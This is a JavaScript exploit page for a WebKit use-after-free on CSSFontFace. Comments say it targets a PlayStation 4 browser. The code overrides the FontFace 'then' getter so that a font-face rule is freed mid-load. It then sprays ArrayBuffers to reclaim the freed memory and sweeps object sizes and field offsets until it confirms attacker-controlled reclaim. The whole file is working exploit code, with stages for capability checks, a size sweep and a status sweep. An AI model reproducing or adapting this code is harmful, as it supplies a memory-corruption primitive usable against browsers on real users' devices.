/* cssfontface 14.04 -- UAF reachability probe.

   The chain's first link is a use-after-free on WebCore::CSSFontFace. A style
   rule is inserted, instanced, then deleted while FontFaceSet::load is still
   walking its matchingFaces array with a raw pointer. That pointer is reclaimed
   with ArrayBuffers sized to CSSFontFace, and the struct the engine keeps
   reading is now attacker bytes.

   The exploit path needs five numbers to continue:
     wk_CSSFontFace_sizeof
     wk_CSSFontFace_m_status
     wk_CSSFontFace_m_featureSettings_m_buffer
     wk_CSSFontFace_m_featureSettings_m_size
     wk_CSSFontFace_m_featureSettings_m_capacity

   This page measures the first two on the console itself, with no kernel read
   and no constants table: sweep the ArrayBuffer size, and look for the sprayed
   buffer whose refcount moved from 1 to 2 when the engine touched the freed
   slot. The refcount bump is status-independent, so the size can be pinned
   before the status byte is known.

   If the sweep finds nothing, the bug does not fire on this WebKit build and
   the hunt moves to a different primitive. Either answer is worth having. */
(function () {
  "use strict";

  var logEl = document.getElementById("log");
  var statusEl = document.getElementById("status");
  var resultsEl = document.getElementById("results");

  var lines = [];

  function log(msg) {
    lines.push(msg);
    if (logEl) {
      logEl.textContent = lines.join("\n");
      logEl.scrollTop = logEl.scrollHeight;
    }
  }

  function say(msg, cls) {
    if (!statusEl) return;
    statusEl.className = cls || "";
    statusEl.textContent = msg;
  }

  function withTimeout(promise, ms, label) {
    return new Promise(function (resolve) {
      var done = false;
      var timer = setTimeout(function () {
        if (!done) {
          done = true;
          resolve({ ok: false, timedOut: true, error: label });
        }
      }, ms);
      promise.then(function (value) {
        if (done) return;
        done = true;
        clearTimeout(timer);
        resolve({ ok: true, value: value });
      }, function (error) {
        if (done) return;
        done = true;
        clearTimeout(timer);
        resolve({ ok: false, error: String(error && error.message ? error.message : error) });
      });
    });
  }

  var Q = new URLSearchParams(location.search);
  function hexArg(name, fallback) {
    var v = Q.get(name);
    if (v === null) return fallback;
    var n = parseInt(v, 16);
    return isNaN(n) ? fallback : n;
  }

  var SPRAY_COUNT = 0xb0;
  var SPRAY_RULE =
    "@font-face { font-family: spray; src: local(Helvetica Bold); unicode-range: U+0043; }";
  var UAF_RULE =
    "@font-face { font-family: b; src: url(nonexistent-font.woff); unicode-range: U+0042; }";

  var SIZES = [0xb8, 0xc0, 0xa8, 0xb0, 0xc8, 0xd0, 0xe0, 0x120, 0x128];
  var STATUSES = [0x7a, 0x78, 0x80, 0x70, 0x120];
  var FAMILIES = ["Helvetica", "Arial", "Sans Serif", "sans-serif", "Times New Roman"];

  /* A must resolve, or the thenable getter never fires and nothing is freed.
     The reference rule uses local(Helvetica), which does not exist on a PS4.
     Ask the engine which families it can actually resolve before trusting it. */
  async function probeFamily(family, timeoutMs) {
    var ff = null;
    try {
      ff = new FontFace("probe-" + family.replace(/\W/g, ""), "local(" + family + ")");
      document.fonts.add(ff);
      var r = await withTimeout(document.fonts.load("1em " + ff.family, "A"), timeoutMs, "family");
      var n = r.ok ? r.value.length : 0;
      if (r.ok) r.value.length = 0;
      return { family: family, ok: r.ok && n > 0, count: n, error: r.error || null };
    } catch (e) {
      return { family: family, ok: false, count: 0, error: String(e.message || e) };
    } finally {
      if (ff) {
        try { document.fonts.delete(ff); } catch (e) { /* gone */ }
      }
    }
  }

  function stage0() {
    var caps = [];
    caps.push(["FontFace", typeof FontFace]);
    caps.push(["document.fonts", typeof document.fonts]);
    caps.push(["fonts.load", document.fonts && typeof document.fonts.load]);
    caps.push(["fonts.add", document.fonts && typeof document.fonts.add]);
    caps.push(["fonts.delete", document.fonts && typeof document.fonts.delete]);
    caps.push(["Uint8Array", typeof Uint8Array]);
    caps.push(["URLSearchParams", typeof URLSearchParams]);
    caps.push(["BigInt", typeof BigInt]);

    try {
      var s = document.createElement("style");
      document.head.appendChild(s);
      s.sheet.insertRule(SPRAY_RULE, 0);
      s.sheet.insertRule(UAF_RULE, 1);
      caps.push(["insertRule", "ok, cssRules=" + s.sheet.cssRules.length]);
      var text = s.sheet.cssRules[1].cssText;
      caps.push(["cssText readable", String(text.indexOf("unicode-range") !== -1)]);
      s.sheet.deleteRule(1);
      s.sheet.deleteRule(0);
      document.head.removeChild(s);
    } catch (e) {
      caps.push(["insertRule", "threw: " + e.message]);
    }

    try {
      var probe = new FontFace("probe", "local(Helvetica)", { unicodeRange: "U+0041" });
      caps.push(["FontFace ctor", "ok, unicodeRange=" + probe.unicodeRange]);
      document.fonts.add(probe);
      document.fonts.delete(probe);
    } catch (e) {
      caps.push(["FontFace ctor", "threw: " + e.message]);
    }

    return caps;
  }

  async function attempt(sizeOf, statusOff, timeoutMs, family) {
    var t0 = Date.now();
    var abs = new Array(SPRAY_COUNT);
    var fired = false;
    var firedError = null;
    var style = null;
    var A = null;
    var fam = family || "Helvetica";
    var sprayRule = "@font-face { font-family: spray; src: local(" + fam +
      " Bold); unicode-range: U+0043; }";
    var uafRule = UAF_RULE;

    var hadThen = Object.prototype.hasOwnProperty.call(FontFace.prototype, "then");
    var oldThen = hadThen ? Object.getOwnPropertyDescriptor(FontFace.prototype, "then") : null;

    try {
      A = new FontFace("a", "local(" + fam + ")", { unicodeRange: "U+0041" });
      document.fonts.add(A);
      void A.loaded;

      style = document.createElement("style");
      document.head.appendChild(style);

      var i;
      for (i = 0; i < SPRAY_COUNT / 4; i++) {
        style.sheet.insertRule(sprayRule, style.sheet.cssRules.length);
      }
      var uafIndex = style.sheet.cssRules.length;
      style.sheet.insertRule(uafRule, style.sheet.cssRules.length);
      for (i = SPRAY_COUNT / 4; i < SPRAY_COUNT; i++) {
        style.sheet.insertRule(sprayRule, style.sheet.cssRules.length);
      }

      void document.body.offsetTop;

      Object.defineProperty(FontFace.prototype, "then", {
        configurable: true,
        get: function () {
          if (this === A && !fired) {
            fired = true;
            try {
              style.sheet.deleteRule(uafIndex);
              void document.body.offsetTop;

              for (var j = style.sheet.cssRules.length - 1; j >= 0; j--) {
                if (style.sheet.cssRules[j].cssText.indexOf("spray") !== -1) {
                  style.sheet.deleteRule(j);
                }
              }
              void document.body.offsetTop;

              for (var k = 0; k < abs.length; k++) {
                var ab = new ArrayBuffer(sizeOf);
                var dv = new DataView(ab);
                dv.setUint32(8, 1, true);
                if (statusOff + 1 <= sizeOf) {
                  dv.setUint8(statusOff, 3);
                }
                abs[k] = ab;
              }
            } catch (e) {
              firedError = String(e && e.message ? e.message : e);
            }
          }
          return undefined;
        }
      });

      var loaded = await withTimeout(document.fonts.load("1em a, b", "AB"), timeoutMs, "fonts.load");

      Object.defineProperty(FontFace.prototype, "then",
        hadThen ? oldThen : { configurable: true, value: undefined });
      if (!hadThen) {
        try { delete FontFace.prototype.then; } catch (e) { /* non-configurable on this build */ }
      }

      var fonts = loaded.ok ? loaded.value : null;
      var report = {
        sizeOf: sizeOf,
        statusOff: statusOff,
        fired: fired,
        firedError: firedError,
        timedOut: !!loaded.timedOut,
        loadError: loaded.error || null,
        fontCount: fonts ? fonts.length : -1,
        unicodeRanges: [],
        reclaimed: [],
        ms: Date.now() - t0
      };

      if (fonts) {
        for (var fi = 0; fi < fonts.length; fi++) {
          var f = fonts[fi];
          var ur = null;
          try { ur = f.unicodeRange; } catch (e) { ur = "<threw>"; }
          report.unicodeRanges.push(String(ur));
        }
      }

      for (var bi = 0; bi < abs.length; bi++) {
        if (!abs[bi]) continue;
        var view = new DataView(abs[bi]);
        var rc = view.getUint32(8, true);
        if (rc !== 1) {
          report.reclaimed.push({ index: bi, refcount: rc });
        }
      }

      if (fonts) {
        try { fonts.length = 0; } catch (e) { /* frozen array on some builds */ }
      }

      return report;
    } finally {
      if (A) {
        try { document.fonts.delete(A); } catch (e) { /* already gone */ }
      }
      if (style && style.parentNode) {
        style.parentNode.removeChild(style);
      }
      abs.length = 0;
      if (Object.prototype.hasOwnProperty.call(FontFace.prototype, "then")) {
        if (hadThen) {
          try { Object.defineProperty(FontFace.prototype, "then", oldThen); } catch (e) { /* ignore */ }
        } else {
          try { delete FontFace.prototype.then; } catch (e) { /* ignore */ }
        }
      }
    }
  }

  function fmt(report) {
    var s = "sizeof=0x" + report.sizeOf.toString(16) +
      " status=0x" + report.statusOff.toString(16) +
      " | fired=" + report.fired +
      " fonts=" + report.fontCount;
    if (report.timedOut) s += " TIMEOUT";
    if (report.loadError) s += " ERR:" + report.loadError;
    if (report.firedError) s += " SPRAYERR:" + report.firedError;
    if (report.unicodeRanges.length) s += " ur=[" + report.unicodeRanges.join(",") + "]";
    if (report.reclaimed.length) {
      s += " RECLAIM=[" + report.reclaimed.map(function (r) {
        return "#" + r.index + ":rc" + r.refcount;
      }).join(" ") + "]";
    }
    s += " " + report.ms + "ms";
    return s;
  }

  function verdict(report) {
    if (!report.fired) return "the thenable getter never fired -- A did not resolve";
    if (report.reclaimed.length === 0) return "nothing reclaimed the freed slot at this size";
    var foundFont = report.unicodeRanges.some(function (u) { return u === "U+0-10FFFF"; });
    if (!foundFont) return "reclaim happened but no default-unicodeRange FontFace -- m_status is wrong";
    return "UAF ACHIEVED -- sizeof and m_status both confirmed";
  }

  var ALL = [];

  function persist(tag) {
    try {
      localStorage.setItem("uaf1404", JSON.stringify({
        when: new Date().toISOString(),
        ua: navigator.userAgent,
        tag: tag || "partial",
        runs: ALL
      }));
    } catch (e) { /* storage full or blocked */ }
  }

  function makeSizes() {
    if (Q.get("wide") !== "1") return SIZES.slice();
    var from = hexArg("from", 0x80);
    var to = hexArg("to", 0x180);
    var step = hexArg("step", 8);
    var out = [];
    for (var s = from; s <= to; s += step) out.push(s);
    return out;
  }

  function oneLine(r) {
    var s = "  sizeof=0x" + r.sizeOf.toString(16) + " fired=" + r.fired +
      " fonts=" + r.fontCount;
    if (r.timedOut) s += " TIMEOUT";
    if (r.loadError) s += " ERR";
    if (r.firedError) s += " SPRAYERR";
    s += " rc=" + r.reclaimed.length;
    if (r.reclaimed.length) {
      s += " [" + r.reclaimed.map(function (x) {
        return "#" + x.index + ":" + x.refcount;
      }).join(" ") + "]";
    }
    if (r.unicodeRanges.length) s += " ur=[" + r.unicodeRanges.join(",") + "]";
    return s;
  }

  async function run() {
    say("running", "run");
    lines.length = 0;
    ALL.length = 0;

    log("=== stage 0: capabilities ===");
    var caps = stage0();
    for (var i = 0; i < caps.length; i++) {
      log("  " + caps[i][0] + ": " + caps[i][1]);
    }

    var sweep = Q.get("sweep") === "1";
    var single = { size: hexArg("size", 0xb8), status: hexArg("status", 0x7a) };
    var timeoutMs = parseInt(Q.get("timeout") || "3000", 10);
    var sweepTimeout = parseInt(Q.get("stimeout") || "900", 10);

    log("");
    log("=== stage 0b: which local families resolve ===");
    var picked = null;
    var forced = Q.get("family");
    var probes = forced ? [forced] : FAMILIES;
    for (var pi = 0; pi < probes.length; pi++) {
      var pr = await probeFamily(probes[pi], Math.min(timeoutMs, 1500));
      log("  " + pr.family + ": " +
        (pr.ok ? "resolves, " + pr.count + " face(s)" : "no (" + (pr.error || "0 faces") + ")"));
      if (pr.ok && picked === null) picked = pr.family;
    }
    if (picked === null) {
      log("  -> no local family resolved. A cannot load, the getter cannot fire.");
      log("     try ?family=<name> with a family this build ships.");
      say("no local font", "bad");
      return;
    }
    log("  -> using " + picked);

    var sizes = sweep ? makeSizes() : [single.size];

    log("");
    log("=== stage 1: " + (sweep ? "size sweep, " + sizes.length + " sizes" : "single attempt") +
      " (status=0x" + single.status.toString(16) + ") ===");

    var t0 = Date.now();
    var best = null;

    for (var si = 0; si < sizes.length; si++) {
      var r = await attempt(sizes[si], single.status, sweep ? sweepTimeout : timeoutMs, picked);
      ALL.push(r);
      log(oneLine(r));
      persist("stage1");
      if (r.reclaimed.length > 0 && best === null) {
        best = r;
        log("    ^ reclaim here");
        if (!sweep) break;
      }
    }
    log("  stage 1 took " + (Date.now() - t0) + "ms");

    if (best === null) {
      for (var bi2 = 0; bi2 < ALL.length; bi2++) {
        if (ALL[bi2].reclaimed.length > 0) { best = ALL[bi2]; break; }
      }
    }

    if (best === null) {
      log("");
      log("=== RESULT: no reclaim at any tried size ===");
      log("    the free either did not happen or landed in a size class not covered.");
      log("    next: ?auto=1&sweep=1&wide=1 to cover 0x80..0x180.");
      say("no reclaim", "bad");
      persist("done-noreclaim");
      return;
    }

    log("");
    log("=== RESULT: reclaim at sizeof=0x" + best.sizeOf.toString(16) + " ===");

    /* the size is pinned. now find the status byte that makes the load resolve. */
    log("");
    log("=== stage 2: status sweep at sizeof=0x" + best.sizeOf.toString(16) + " ===");
    var win = null;
    for (var ti = 0; ti < STATUSES.length; ti++) {
      var r2 = await attempt(best.sizeOf, STATUSES[ti], Math.max(timeoutMs, 2500), picked);
      ALL.push(r2);
      log(oneLine(r2));
      persist("stage2");
      var hasDefault = false;
      for (var ui = 0; ui < r2.unicodeRanges.length; ui++) {
        if (r2.unicodeRanges[ui] === "U+0-10FFFF") hasDefault = true;
      }
      if (r2.fontCount === 2 && hasDefault) {
        win = r2;
        log("    ^ both conditions met");
        break;
      }
    }

    if (win !== null) {
      log("");
      log("=== UAF ACHIEVED ON THIS BUILD ===");
      log("  sizeof = 0x" + win.sizeOf.toString(16));
      log("  m_status = 0x" + win.statusOff.toString(16));
      log("  refcount offset 8, buffers reclaimed: " + win.reclaimed.length);
      say("UAF ACHIEVED", "ok");
      persist("done-uaf");
    } else {
      log("");
      log("=== size pinned, status not found in the tried set ===");
      log("    next: ?size=0x" + best.sizeOf.toString(16) + "&status=<candidate>");
      say("size 0x" + best.sizeOf.toString(16) + ", status unknown", "run");
      persist("done-partial");
    }

    if (resultsEl) {
      resultsEl.textContent = ALL.map(oneLine).join("\n");
    }
  }

  window.uaf1404 = { run: run, attempt: attempt, stage0: stage0, dump: function () { return ALL; } };

  if (Q.get("auto") === "1") {
    run();
  } else {
    say("idle", "");
    log("press run, or load this page with ?auto=1");
  }
})();
